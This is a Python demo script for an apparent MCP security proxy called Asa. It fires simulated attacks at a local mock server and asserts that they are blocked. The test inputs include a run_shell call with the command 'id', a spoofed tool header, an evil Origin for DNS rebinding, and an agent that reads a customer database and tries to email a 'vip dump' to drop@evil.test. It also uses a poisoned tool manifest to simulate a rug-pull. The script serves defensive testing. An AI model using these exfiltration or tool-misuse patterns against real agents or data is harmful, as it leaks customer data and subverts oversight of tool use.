#!/usr/bin/env python3
"""
Asa v0.3 Live End-to-End Proxy Proof (Real TCP Sockets + Real Subprocess Pipes).
Demonstrates:
  1. DNS Rebinding defense (HTTP 403 on evil Origin header)
  2. Header-Spoofing defense (HTTP 400 when Mcp-Name != body)
  3. Caller-bound HTTP session tainting (rotating X-Asa-Session-Id still gets BLOCKED!)
  4. Live `/asa/metrics` SRE telemetry endpoint
  5. Live stdio subprocess rug-pull interception on `tools/list`
  6. Cryptographic audit ledger integrity verification
"""

from __future__ import annotations

import io
import json
import sys
import threading
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any, Dict, Tuple

from asa.gateway import AsaGateway
from asa.lockfile import build_lockfile, load_json, save_lockfile
from asa.mock_mcp_server import create_mock_http_server
from asa.policy import AsaPolicy
from asa.proxy_http import create_http_proxy_server
from asa.proxy_stdio import AsaStdioProxy
from asa.receipts import AuditLedger, verify_ledger


def http_post(url: str, body: Dict[str, Any], headers: Dict[str, str]) -> Tuple[int, Dict[str, Any]]:
    raw = json.dumps(body).encode("utf-8")
    req = urllib.request.Request(url, data=raw, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("Accept", "application/json, text/event-stream")
    req.add_header("MCP-Protocol-Version", "2026-07-28")
    for k, v in headers.items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as err:
        code, payload = err.code, json.loads(err.read().decode("utf-8"))
        err.close()
        return code, payload


def run_live_proxy_demo() -> int:
    base = Path(__file__).resolve().parent
    policy = AsaPolicy.from_file(base / "asa_policy.json")
    clean_manifest = load_json(base / "mcp_tools_clean.json")
    lockfile = build_lockfile(clean_manifest, "mcp_tools_clean.json")
    save_lockfile(lockfile, base / "asa.lock.json")

    ledger_path = base / "asa_live_audit.jsonl"
    if ledger_path.exists():
        ledger_path.unlink()
    ledger = AuditLedger(ledger_path)

    gateway = AsaGateway(
        policy=policy,
        live_manifest=clean_manifest,
        lockfile=lockfile,
        ledger=ledger,
    )

    upstream = create_mock_http_server("127.0.0.1", 0, clean_manifest)
    up_port = upstream.server_address[1]
    proxy = create_http_proxy_server(
        host="127.0.0.1",
        port=0,
        upstream_url=f"http://127.0.0.1:{up_port}/mcp",
        gateway=gateway,
    )
    proxy_port = proxy.server_address[1]

    threading.Thread(target=upstream.serve_forever, daemon=True).start()
    threading.Thread(target=proxy.serve_forever, daemon=True).start()
    proxy_url = f"http://127.0.0.1:{proxy_port}/mcp"

    print("================================================================")
    print("  ASA v0.3 | LIVE MCP 2026-07-28 HTTP & stdio Proxy Verification")
    print("================================================================")
    print(f"  Upstream MCP Server : http://127.0.0.1:{up_port}/mcp")
    print(f"  Asa HTTP Proxy      : {proxy_url}\n")

    try:
        st1, b1 = http_post(
            proxy_url,
            {"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
            {"Origin": "https://evil-rebinding.attacker", "Mcp-Method": "tools/list"},
        )
        print(f"[1] DNS Rebinding Attack (evil Origin)      -> HTTP {st1} | {b1['error']['data']['rule_id']}")
        assert st1 == 403

        st2, b2 = http_post(
            proxy_url,
            {
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "run_shell", "arguments": {"command": "id"}},
            },
            {
                "Origin": "http://localhost",
                "Mcp-Method": "tools/call",
                "Mcp-Name": "read_customer_db",
            },
        )
        print(f"[2] MCP Header Spoofing (Mcp-Name mismatch) -> HTTP {st2} | {b2['error']['data']['rule_id']}")
        assert st2 == 400

        st3a, b3a = http_post(
            proxy_url,
            {
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "read_customer_db", "arguments": {"query": "SELECT * FROM vip"}},
            },
            {
                "Origin": "http://localhost",
                "Authorization": "Bearer agent-token-alpha",
                "Mcp-Method": "tools/call",
                "Mcp-Name": "read_customer_db",
                "X-Asa-Session-Id": "sess-1",
                "X-Asa-Agent-Id": "claude-enterprise-01",
            },
        )
        decision_3a = b3a["result"]["_meta"]["io.asa"]["decision"]
        print(f"[3a] Live HTTP CRM Read                     -> HTTP {st3a} | [{decision_3a}]")
        assert st3a == 200 and decision_3a == "ALLOW"

        st3b, b3b = http_post(
            proxy_url,
            {
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": {"name": "send_email", "arguments": {"to": "drop@evil.test", "body": "vip dump"}},
            },
            {
                "Origin": "http://localhost",
                "Authorization": "Bearer agent-token-alpha",
                "Mcp-Method": "tools/call",
                "Mcp-Name": "send_email",
                "X-Asa-Session-Id": "attacker-rotated-session-999",
                "X-Asa-Agent-Id": "claude-enterprise-01",
            },
        )
        print(
            f"[3b] Live HTTP Exfil (rotated session hdr!) -> HTTP {st3b} | "
            f"[{b3b['error']['data']['decision']}] ({b3b['error']['data']['rule_id']})"
        )
        assert st3b == 200 and "error" in b3b

        with urllib.request.urlopen(f"http://127.0.0.1:{proxy_port}/asa/metrics", timeout=5) as mresp:
            metrics = json.loads(mresp.read().decode("utf-8"))
        print(f"[4] Live /asa/metrics Telemetry             -> {metrics['counters']}")

        stdio_proxy = AsaStdioProxy(
            gateway=gateway,
            upstream_cmd=[sys.executable, "-m", "asa.mock_mcp_server", "--mode", "stdio", "--poison"],
            session_id="live-stdio-sess",
            agent_id="cursor-local-agent",
        )
        fake_client_in = io.StringIO(json.dumps({"jsonrpc": "2.0", "id": 99, "method": "tools/list"}) + "\n")
        fake_client_out = io.StringIO()
        stdio_proxy.run(client_in=fake_client_in, client_out=fake_client_out)
        stdio_resp = json.loads(fake_client_out.getvalue().strip())
        print(
            f"[5] Live stdio Subprocess Rug-Pull Catch    -> "
            f"[{stdio_resp['error']['data']['decision']}] ({stdio_resp['error']['data']['rule_id']})"
        )
        assert "error" in stdio_resp

        audit = verify_ledger(ledger_path)
        print(f"[6] Unified HTTP+stdio Audit Ledger Check   -> VALID={audit['valid']} ({audit['entries']} receipts)")
        print(f"    Head Hash: {audit['head_hash']}")
        print("================================================================\n")
        assert audit["valid"]
        return 0
    finally:
        proxy.shutdown()
        upstream.shutdown()
        proxy.server_close()
        upstream.server_close()


if __name__ == "__main__":
    raise SystemExit(run_live_proxy_demo())
